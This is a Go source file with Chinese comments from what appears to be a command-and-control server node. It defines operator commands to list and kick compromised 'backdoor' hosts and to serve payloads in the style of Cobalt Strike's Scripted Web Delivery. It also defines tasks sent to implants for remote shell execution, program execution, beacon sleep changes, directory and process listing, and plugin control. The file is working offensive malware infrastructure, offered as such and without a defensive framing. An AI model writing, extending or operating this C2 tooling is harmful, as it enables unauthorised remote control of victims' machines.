package main

import (
	"context"
	"fmt"
	"sort"
	"strconv"
	"strings"
	"time"

	"xuantong/sdk/workersdk"
	"xuantong/tcpproto"
)

// ConsoleCommands 实现 listenerworker.ConsoleProvider：节点运维控制台命令。
//
// 这是**节点运维面**，不是对主机的业务操作：命令不产任务、不要求主机在线，
// 也不会出现在能力清单里。help 由 SDK 固定渲染，这里只注册自己的命令。
func (s *service) ConsoleCommands() []workersdk.ConsoleCommand {
	return []workersdk.ConsoleCommand{
		{
			Name:    "hosts",
			Summary: "列出台账里的主机（id / 主机名 / 账户 / 在线 / 待执行任务）",
			Usage:   "hosts [--all]（默认全部，--offline 只看离线）",
			Run:     s.consoleHosts,
		},
		{
			Name:    "sessions",
			Summary: "列出数据面会话（会话 id / 对端地址 / 最近心跳 / 自报 sleep）",
			Usage:   "sessions",
			Run:     s.consoleSessions,
		},
		{
			Name:    "stats",
			Summary: "节点队列与主机计数（在线主机数、待执行任务数、连接数）",
			Usage:   "stats",
			Run:     s.consoleStats,
		},
		{
			Name:    "kick",
			Summary: "断开指定主机的当前会话（后门会自动重连）",
			Usage:   "kick <host_id>",
			Run:     s.consoleKick,
		},
		// payload 是 CS Scripted Web Delivery 风格的下载服务：作用域只在
		// 本节点自身（控制台命令 + 一个临时的本地 HTTP 端口），不新增 RPC、
		// 不改 master、不进能力清单。
		payloadConsoleCommand(s),
	}
}

// consoleHosts 渲染主机台账。
func (s *service) consoleHosts(_ context.Context, args []string) (string, error) {
	mode := ""
	if len(args) > 0 {
		mode = args[0]
	}
	hosts := s.led.listHosts()
	var b strings.Builder
	fmt.Fprintf(&b, "%-36s %-20s %-18s %-6s %-8s %s\n", "ID", "HOSTNAME", "USER", "ONLINE", "PENDING", "REMARK")
	shown := 0
	var online, offline int
	for _, h := range hosts {
		if h.GetOnline() {
			online++
		} else {
			offline++
		}
		switch mode {
		case "--offline":
			if h.GetOnline() {
				continue
			}
		case "--all", "":
		default:
			return "", fmt.Errorf("用法：hosts [--all|--offline]")
		}
		sum, _ := s.led.hostView(h.GetId())
		fmt.Fprintf(&b, "%-36s %-20s %-18s %-6t %-8d %s\n",
			clip(h.GetId(), 36), clip(h.GetHostname(), 20),
			clip(h.GetUsername(), 18), h.GetOnline(), sum.PendingTasks,
			clip(h.GetRemark(), 40))
		shown++
	}
	fmt.Fprintf(&b, "（共 %d 台：在线 %d，离线 %d；本页显示 %d 条）\n", len(hosts), online, offline, shown)
	return b.String(), nil
}

// consoleSessions 渲染会话状态：在线判定只看这条表里的最近心跳。
func (s *service) consoleSessions(_ context.Context, args []string) (string, error) {
	if len(args) > 0 {
		return "", fmt.Errorf("用法：sessions")
	}
	list := s.led.sessions()
	var b strings.Builder
	fmt.Fprintf(&b, "%-36s %-36s %-22s %-6s %-8s %s\n", "HOST", "SESSION", "REMOTE", "ONLINE", "SLEEP", "LAST SEEN")
	now := time.Now()
	for _, sum := range list {
		last := "-"
		if !sum.LastSeen.IsZero() {
			last = fmt.Sprintf("%s（%s 前）", sum.LastSeen.Format("15:04:05"), now.Sub(sum.LastSeen).Truncate(time.Second))
		}
		fmt.Fprintf(&b, "%-36s %-36s %-22s %-6t %-8s %s\n",
			clip(sum.ID, 36), clip(sum.SessionID, 36),
			clip(sum.Remote, 22), sum.Online,
			fmt.Sprintf("%ds", sum.SleepSeconds), last)
	}
	fmt.Fprintf(&b, "（共 %d 台主机；空会话表示后门未连接）\n", len(list))
	return b.String(), nil
}

// consoleStats 渲染队列计数。
func (s *service) consoleStats(_ context.Context, args []string) (string, error) {
	if len(args) > 0 {
		return "", fmt.Errorf("用法：stats")
	}
	hosts, tasks := s.led.stats()
	conns := 0
	if s.ingress != nil {
		conns = s.ingress.sessionCount()
	}
	var b strings.Builder
	fmt.Fprintf(&b, "在线主机：%d\n", hosts)
	fmt.Fprintf(&b, "待执行任务：%d\n", tasks)
	fmt.Fprintf(&b, "数据面连接：%d\n", conns)
	fmt.Fprintf(&b, "队列上限：每主机 %d 条\n", maxQueuePerHost)
	fmt.Fprintf(&b, "数据面监听：%s\n", s.ingressAddr())
	return b.String(), nil
}

// consoleKick 断开一台主机的会话。
func (s *service) consoleKick(_ context.Context, args []string) (string, error) {
	if len(args) != 1 {
		return "", fmt.Errorf("用法：kick <host_id>")
	}
	id, err := s.led.kick(args[0])
	if err != nil {
		return "", err
	}
	return fmt.Sprintf("已断开主机 %s 的会话 %s（后门将按退避重连）", args[0], id), nil
}

// ingressAddr 返回数据面监听地址（未启用时给出说明）。
func (s *service) ingressAddr() string {
	if s.ingress == nil {
		return "未启用"
	}
	return s.ingress.addr()
}

// HostCommands 实现 listenerworker.HostCommandProvider：主机后门指令集。
//
// 固定指令 shell / execute 必须注册且 RawArgs 分别为 true / false；help 由 SDK
// 固定渲染，不得注册。任务类指令一律返回 HostTask，由 SDK 适配层经
// Service.SendCommand 入队——不在这里自建队列，任务日志与结果匹配才能保持一致。
func (s *service) HostCommands() []workersdk.HostCommand {
	return []workersdk.HostCommand{
		{
			Name:    workersdk.HostCmdShell,
			Summary: "在目标系统 shell 执行命令（0xA1）",
			Usage:   "shell <命令>",
			RawArgs: true,
			Run: func(_ context.Context, req workersdk.HostCommandRequest) (workersdk.HostCommandResult, error) {
				return taskResult(tcpproto.TaskCommand, req.Raw)
			},
		},
		{
			Name:    workersdk.HostCmdExecute,
			Summary: "直接执行程序（0xB2，不经 shell）",
			Usage:   "execute <路径> [参数...]",
			Run: func(_ context.Context, req workersdk.HostCommandRequest) (workersdk.HostCommandResult, error) {
				if len(req.Args) == 0 {
					return workersdk.HostCommandResult{}, fmt.Errorf("用法：execute <路径> [参数...]")
				}
				content := req.Args[0]
				if len(req.Args) > 1 {
					content += "|" + strings.Join(req.Args[1:], " ")
				}
				return taskResult(tcpproto.TaskExecFile, content)
			},
		},
		{
			Name:    "sleep",
			Summary: "调整后门心跳间隔（0x002，单位秒）",
			Usage:   "sleep <秒>",
			Run: func(_ context.Context, req workersdk.HostCommandRequest) (workersdk.HostCommandResult, error) {
				if len(req.Args) != 1 {
					return workersdk.HostCommandResult{}, fmt.Errorf("用法：sleep <秒>")
				}
				secs, err := tcpproto.SleepSeconds(req.Args[0])
				if err != nil {
					return workersdk.HostCommandResult{}, err
				}
				return taskResult(tcpproto.TaskSetSleep, fmt.Sprintf("%d", secs))
			},
		},
		{
			Name:    "dir",
			Summary: "列出目标目录（0xA4，结果经任务日志与目录缓存查看）",
			Usage:   "dir <路径>",
			RawArgs: true,
			Run: func(_ context.Context, req workersdk.HostCommandRequest) (workersdk.HostCommandResult, error) {
				path := strings.TrimSpace(req.Raw)
				if path == "" {
					return workersdk.HostCommandResult{}, fmt.Errorf("用法：dir <路径>")
				}
				return taskResult(tcpproto.TaskDirList, path)
			},
		},
		{
			Name:    "proc",
			Summary: "刷新进程列表快照（0xA2 v2）",
			Usage:   "proc",
			Run: func(_ context.Context, req workersdk.HostCommandRequest) (workersdk.HostCommandResult, error) {
				if len(req.Args) > 0 {
					return workersdk.HostCommandResult{}, fmt.Errorf("用法：proc")
				}
				return taskResult(tcpproto.TaskProcessList, "")
			},
		},
		{
			Name:    "plugin",
			Summary: "插件治理（0xAB）：list 列出后门运行中的插件，kill <编号> 终止指定插件",
			Usage:   "plugin list | plugin kill <编号>",
			Run: func(_ context.Context, req workersdk.HostCommandRequest) (workersdk.HostCommandResult, error) {
				if len(req.Args) == 0 {
					return workersdk.HostCommandResult{}, fmt.Errorf("用法：plugin list | plugin kill <编号>")
				}
				// 后门没声明 plugin_ctl_v1 就不会实现 0xAB——下发了也只会回
				// 「不支持该功能」。这里先按后门自述的能力拦一道，不给操作员
				// 一个必然失败的入口。
				if !req.Host.HasCap(capPluginControl) {
					return workersdk.HostCommandResult{}, fmt.Errorf(
						"该主机未实现插件治理（后门未声明 %s），无法管理运行中的插件", capPluginControl)
				}
				switch {
				case len(req.Args) == 1 && strings.EqualFold(req.Args[0], "list"):
					return taskResult(tcpproto.TaskPluginControl, tcpproto.PluginControlList)
				case len(req.Args) == 2 && strings.EqualFold(req.Args[0], "kill"):
					id, err := strconv.ParseUint(strings.TrimSpace(req.Args[1]), 10, 32)
					if err != nil || id == 0 {
						return workersdk.HostCommandResult{}, fmt.Errorf("插件编号非法：%q", req.Args[1])
					}
					return taskResult(tcpproto.TaskPluginControl,
						tcpproto.PluginControlKill+"|"+strconv.FormatUint(uint64(id), 10))
				default:
					return workersdk.HostCommandResult{}, fmt.Errorf("用法：plugin list | plugin kill <编号>")
				}
			},
		},
		{
			Name:    "peers",
			Summary: "列出本节点台账中的主机（本地输出，不产生任务）",
			Usage:   "peers",
			Run: func(_ context.Context, req workersdk.HostCommandRequest) (workersdk.HostCommandResult, error) {
				if len(req.Args) > 0 {
					return workersdk.HostCommandResult{}, fmt.Errorf("用法：peers")
				}
				hosts := s.led.listHosts()
				ids := make([]string, 0, len(hosts))
				for _, h := range hosts {
					state := "offline"
					if h.GetOnline() {
						state = "online"
					}
					ids = append(ids, fmt.Sprintf("%s  %s  %s", h.GetId(), clip(h.GetHostname(), 20), state))
				}
				sort.Strings(ids)
				if len(ids) == 0 {
					return workersdk.HostCommandResult{Output: "台账为空"}, nil
				}
				return workersdk.HostCommandResult{Output: strings.Join(ids, "\n")}, nil
			},
		},
	}
}

// clip 按字符数做**表格单元格**截断：超长只补一个省略号，不加「摘要超长」尾注
// （尾注会挤坏等宽表格的对齐，那是给单行摘要用的）。
func clip(s string, maxRunes int) string {
	if maxRunes <= 0 {
		return s
	}
	runes := []rune(s)
	if len(runes) <= maxRunes {
		return s
	}
	return string(runes[:maxRunes-1]) + "…"
}

// capPluginControl 是后门声明「支持 0xAB 插件治理」的能力标识。
const capPluginControl = "plugin_ctl_v1"

// taskResult 构造一条任务类指令的结果。
func taskResult(taskType, content string) (workersdk.HostCommandResult, error) {
	return workersdk.HostCommandResult{Task: &workersdk.HostTask{Type: taskType, Content: content}}, nil
}
